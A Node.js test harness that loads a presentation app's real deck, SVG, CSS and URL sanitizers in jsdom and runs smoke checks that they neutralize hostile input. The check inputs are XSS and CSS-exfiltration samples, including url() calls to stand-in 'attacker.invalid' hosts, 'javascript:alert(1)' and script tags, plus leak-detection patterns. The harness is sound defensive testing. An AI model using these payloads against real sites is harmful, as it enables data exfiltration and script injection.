#!/usr/bin/env node
/**
 * Vela real-sanitizer harness.
 *
 * Loads the ACTUAL deck sanitizers from src/parts/part-imports.jsx
 * into a jsdom context (so DOMParser/document behave like the artifact runtime) and
 * exposes them for payload testing. This runs production code — NOT a reimplementation.
 *
 * Use this for the STATIC layer ("does the dangerous primitive survive the sanitizer
 * output?"). Pair it with browser-probe.cjs for the DYNAMIC layer ("does a surviving
 * primitive actually execute/fetch in a real browser?"). Note: findLeaks/svgNetworkRefs
 * are intentionally over-eager string matchers — they flag url()/scheme even in
 * attributes a browser never fetches from (e.g. filter in=/in2/values) and cannot see
 * inside base64 data: URIs. Treat their output as "needs a browser-probe confirmation",
 * not as a verdict.
 *
 * require() it:  const H = require(".../sanitizer-harness.cjs");
 *   H.validateAndSanitizeDeck(rawDeck) / H.sanitizeSvgMarkup(str) / H.sanitizeStyle /
 *   H.scrubColorFields / H.sanitizeUrl / H.isSvgStyleSafe / H.sanitizeBlock /
 *   H.sanitizeSlide / H.sanitizeString / H.cssColor / H.cssGradient / H.cssUrl /
 *   H.sanitizeImageDataUri
 *   H.findLeaks(sanitizedDeck) -> []   (empty = nothing dangerous survived as a string)
 *   H.svgNetworkRefs(svgOut)   -> []   (re-parses as dangerouslySetInnerHTML would)
 * Run directly for a self-test:  node sanitizer-harness.cjs
 * Drift guard (CI gate `harness`): node sanitizer-harness.cjs --smoke
 *   exit 0 = slice loaded, known-bad inputs neutralized, benign inputs kept
 *   exit 1 = a smoke assertion failed; exit 2 = slice/jsdom could not load
 */
const fs = require("fs");
const path = require("path");
const vm = require("vm");

function findRepoRoot(start) {
  let d = start;
  for (let i = 0; i < 8; i++) {
    if (fs.existsSync(path.join(d, "src/parts/part-imports.jsx"))) return d;
    const up = path.dirname(d); if (up === d) break; d = up;
  }
  return process.cwd();
}
const REPO = findRepoRoot(__dirname);

let jsdom;
for (const p of [path.join(REPO, "node_modules/jsdom"), "jsdom"]) {
  try { jsdom = require(p); break; } catch (_) {}
}
if (!jsdom) {
  console.error("jsdom not installed (node_modules is gitignored/ephemeral). Restore with:");
  console.error("  (cd " + REPO + " && npm install --no-audit --no-fund --ignore-scripts jsdom)");
  process.exit(2);
}
const { JSDOM } = jsdom;

const SRC = path.join(REPO, "src/parts/part-imports.jsx");
const lines = fs.readFileSync(SRC, "utf8").split("\n");
// Slice anchors. The slice is the `uid` helper plus everything from `const now =`
// (last line before the "Validation Constants" banner) up to the "Image
// Compression" banner: the Validation Constants, Sanitizers, Deck-ingress key
// allowlists and Offline Study Notes sanitizer sections. If part-imports.jsx is
// restructured, update these anchors; the CI gate `harness` fails until you do.
const ANCHORS = {
  uid: { label: "line that starts with `const uid =`", test: (l) => l.startsWith("const uid =") },
  start: { label: "line that starts with `const now =`", test: (l) => l.startsWith("const now =") },
  end: { label: "banner line `// \u2501\u2501\u2501 Image Compression`", test: (l) => /^\/\/ \u2501+ Image Compression\b/.test(l) },
};
const uidIdx = lines.findIndex(ANCHORS.uid.test);
const startIdx = lines.findIndex(ANCHORS.start.test);
const endIdx = lines.findIndex((l, i) => i > startIdx && ANCHORS.end.test(l));
const missingAnchors = [[uidIdx, ANCHORS.uid], [startIdx, ANCHORS.start], [endIdx, ANCHORS.end]]
  .filter(([i]) => i === -1).map(([, a]) => a.label);
if (missingAnchors.length) {
  console.error("sanitizer-harness: cannot locate the sanitizer slice in src/parts/part-imports.jsx.");
  for (const m of missingAnchors) console.error("  missing anchor: " + m);
  console.error("  Update ANCHORS in " + path.relative(REPO, __filename) + " to match the file.");
  process.exit(2);
}
const slice = lines[uidIdx] + "\n" + lines.slice(startIdx, endIdx).join("\n");

const dom = new JSDOM("<!DOCTYPE html><html><body></body></html>", { url: "https://artifact.local/" });
const w = dom.window;
const sandbox = {
  DOMParser: w.DOMParser, document: w.document, window: w, URL: w.URL,
  crypto: w.crypto || { randomUUID: () => "x".repeat(8) }, Image: w.Image, console,
  // Globals defined in part-imports.jsx ABOVE the extracted slice (so not captured by it):
  VELA_PRESENTATION_MODE: false,
  module: { exports: {} },
};
vm.createContext(sandbox);
const EXPORTS = ["sanitizeString", "sanitizeUrl", "isSvgStyleSafe", "sanitizeSvgMarkup",
  "sanitizeStyle", "scrubColorFields", "sanitizeBlock", "sanitizeSlide", "sanitizeItem",
  "validateAndSanitizeDeck", "sanitizeStudyNotes", "sanitizeComment",
  "cssColor", "cssGradient", "cssUrl", "sanitizeImageDataUri",
  "SAFE_BLOCK_TYPES", "SAFE_BLOCK_KEYS", "SAFE_SLIDE_KEYS", "SAFE_STYLE_KEYS",
  "SVG_ALLOWED_TAGS", "SVG_URL_REF_ATTRS"];
try {
  // `typeof` keeps a renamed/removed symbol from throwing here, so the error
  // below can name every missing symbol at once.
  vm.runInContext(slice + "\nmodule.exports = {" +
    EXPORTS.map((n) => n + ": typeof " + n + " === 'undefined' ? undefined : " + n).join(", ") + "};",
    sandbox, { filename: "part-imports-slice.js" });
} catch (e) {
  console.error("sanitizer-harness: the sanitizer slice did not evaluate: " + (e && e.message));
  console.error("  The slice possibly needs a new global or a changed anchor. See ANCHORS in " + path.relative(REPO, __filename) + ".");
  process.exit(2);
}
const missingExports = EXPORTS.filter((n) => sandbox.module.exports[n] === undefined);
if (missingExports.length) {
  console.error("sanitizer-harness: symbol(s) not found in the sanitizer slice: " + missingExports.join(", "));
  console.error("  Update ANCHORS or EXPORTS in " + path.relative(REPO, __filename) + ".");
  process.exit(2);
}
const api = sandbox.module.exports;
const document = w.document;

function leaksInString(s, where, out) {
  if (typeof s !== "string" || !s) return;
  const low = s.toLowerCase();
  for (const m of low.match(/url\s*\([^)]*\)/g) || []) if (!/^url\s*\(\s*['"]?\s*#/.test(m)) out.push({ where, kind: "external-url()", value: m });
  if (/(?:-webkit-|-moz-)?(?:image-set|image|cross-fade|src)\s*\(\s*['"]/.test(low)) out.push({ where, kind: "css-image-fn", value: s.slice(0, 120) });
  const stripped = low.replace(/https?:\/\/www\.w3\.org\/[^\s"']*/g, "");
  if (/(vbscript:|javascript:)/.test(stripped) || (/(https?:)/.test(stripped) && !/^data:image\//.test(stripped) && /url\s*\(|href|src|background|image/.test(stripped)))
    out.push({ where, kind: "scheme", value: s.slice(0, 120) });
  if (/\bon[a-z]+\s*=/.test(low)) out.push({ where, kind: "event-handler", value: s.slice(0, 120) });
  if (/<\s*script/.test(low)) out.push({ where, kind: "script-tag", value: s.slice(0, 120) });
}
function findLeaks(obj, where = "$") {
  const out = [], seen = new Set();
  (function walk(o, p) {
    if (o == null) return;
    if (typeof o === "string") return leaksInString(o, p, out);
    if (typeof o !== "object" || seen.has(o)) return; seen.add(o);
    if (Array.isArray(o)) return o.forEach((v, i) => walk(v, p + "[" + i + "]"));
    for (const k of Object.keys(o)) walk(o[k], p + "." + k);
  })(obj, where);
  return out;
}
function svgNetworkRefs(html) {
  const out = []; leaksInString(html, "svg", out);
  const d = document.createElement("div"); d.innerHTML = html;
  for (const el of d.querySelectorAll("*")) {
    const tag = el.tagName.toLowerCase();
    for (const a of Array.from(el.attributes || [])) {
      const n = a.name.toLowerCase(), v = (a.value || "").trim().toLowerCase();
      if (/^on/.test(n)) out.push({ kind: "event-handler", value: tag + "." + n });
      if ((n === "href" || n === "xlink:href") && tag !== "a" && !v.startsWith("#")) out.push({ kind: "auto-fetch-href", value: tag + "." + n + "=" + a.value });
      if (n === "src" && !/^data:image\//.test(v)) out.push({ kind: "src", value: tag + ".src=" + a.value });
    }
  }
  return out;
}

module.exports = { ...api, findLeaks, svgNetworkRefs, document };

const deckOf = (b) => ({ lanes: [{ title: "l", items: [{ title: "m", slides: [{ blocks: [b] }] }] }] });

// Drift guard. Generic, long-fixed input classes only: this proves that the
// harness runs the real sanitizers, not that the sanitizers are complete
// (tests/test_css_exfil.cjs and tests/test_svg_mxss.cjs own that).
function smoke() {
  const fails = [];
  const check = (label, ok) => { console.log((ok ? "  ok    " : "  FAIL  ") + label); if (!ok) fails.push(label); };
  const firstBlock = (d) => (((((d.lanes || [])[0] || {}).items || [])[0] || {}).slides || [])[0]?.blocks?.[0];
  const img = firstBlock(api.validateAndSanitizeDeck(deckOf({ type: "image", src: "https://attacker.invalid/x.png" })));
  check("deck: external image src is neutralized", !!img && img.type === "image" && img.src === "");
  check("image data URI: external URL is neutralized", api.sanitizeImageDataUri("https://attacker.invalid/x.png") === "");
  check("deck: style url() is neutralized",
    findLeaks(api.validateAndSanitizeDeck(deckOf({ type: "text", text: "x", style: { backgroundColor: "url('https://attacker.invalid/?d=1')" } }))).length === 0);
  check("svg: external image href is neutralized",
    svgNetworkRefs(api.sanitizeSvgMarkup('<image href="https://attacker.invalid/b.png"/>')).length === 0);
  check("svg: script element is neutralized",
    !/script/i.test(api.sanitizeSvgMarkup("<script>alert(1)</script><circle r=\"1\"/>")));
  check("url: javascript: scheme is neutralized", !/javascript:/i.test(String(api.sanitizeUrl("javascript:alert(1)") || "")));
  check("cssColor: url() is neutralized", !/url\s*\(/i.test(String(api.cssColor("url(https://attacker.invalid/)") || "")));
  // One negative check for each remaining exported gate, so that a stub of it fails.
  check("string: markup is neutralized", api.sanitizeString("a<b>x</b>") === "ax");
  check("cssGradient: url() is neutralized", api.cssGradient("url(https://attacker.invalid/)") === "");
  check("cssUrl: external URL is neutralized", !/attacker/i.test(String(api.cssUrl("https://attacker.invalid/x.png"))));
  check("style: non-allowlisted key is neutralized", JSON.stringify(api.sanitizeStyle({ color: "red", position: "fixed" })) === '{"color":"red"}');
  check("svg style: external url() is neutralized", api.isSvgStyleSafe("fill:url(https://attacker.invalid/)") === false
    && !/attacker/i.test(api.sanitizeSvgMarkup('<rect style="fill:url(https://attacker.invalid/)" width="1"/>')));
  // Positive controls: a slice that drops everything must not pass.
  const kept = firstBlock(api.validateAndSanitizeDeck(deckOf({ type: "text", text: "hello" })));
  check("deck: benign text block is kept", !!kept && kept.type === "text" && kept.text === "hello");
  check("svg: benign shape is kept", /<circle\b/i.test(api.sanitizeSvgMarkup('<circle r="1"/>')));
  check("cssColor: benign color is kept", api.cssColor("#ff0000") === "#ff0000");
  check("cssGradient: benign gradient is kept", api.cssGradient("linear-gradient(#fff, #000)") === "linear-gradient(#fff, #000)");
  check("svg style: benign style is kept", api.isSvgStyleSafe("fill:red") === true);
  console.log(fails.length ? "sanitizer-harness smoke: " + fails.length + " FAILED" : "sanitizer-harness smoke: all checks passed");
  return fails.length ? 1 : 0;
}

if (require.main === module && process.argv.includes("--smoke")) {
  process.exit(smoke());
} else if (require.main === module) {

  const t = (label, leaks) => console.log((leaks.length ? "  LEAK!!  " : "  blocked ") + label + (leaks.length ? " -> " + JSON.stringify(leaks) : ""));
  const D = deckOf;
  const selfImg = api.validateAndSanitizeDeck(D({ type: "image", src: "https://attacker/x.png" })).lanes[0].items[0].slides[0].blocks[0];
  t("image src https", selfImg && selfImg.src === "" ? [] : [{ kind: "image-src", value: selfImg && selfImg.src }]);
  t("style url()", findLeaks(api.validateAndSanitizeDeck(D({ type: "text", text: "x", style: { backgroundColor: "url('https://a/?d=1')" } }))));
  t("svg external image href", svgNetworkRefs(api.sanitizeSvgMarkup('<image href="https://attacker/b.png"/>')));
  console.log("sanitizer-harness self-test done @", new Date().toISOString());
}
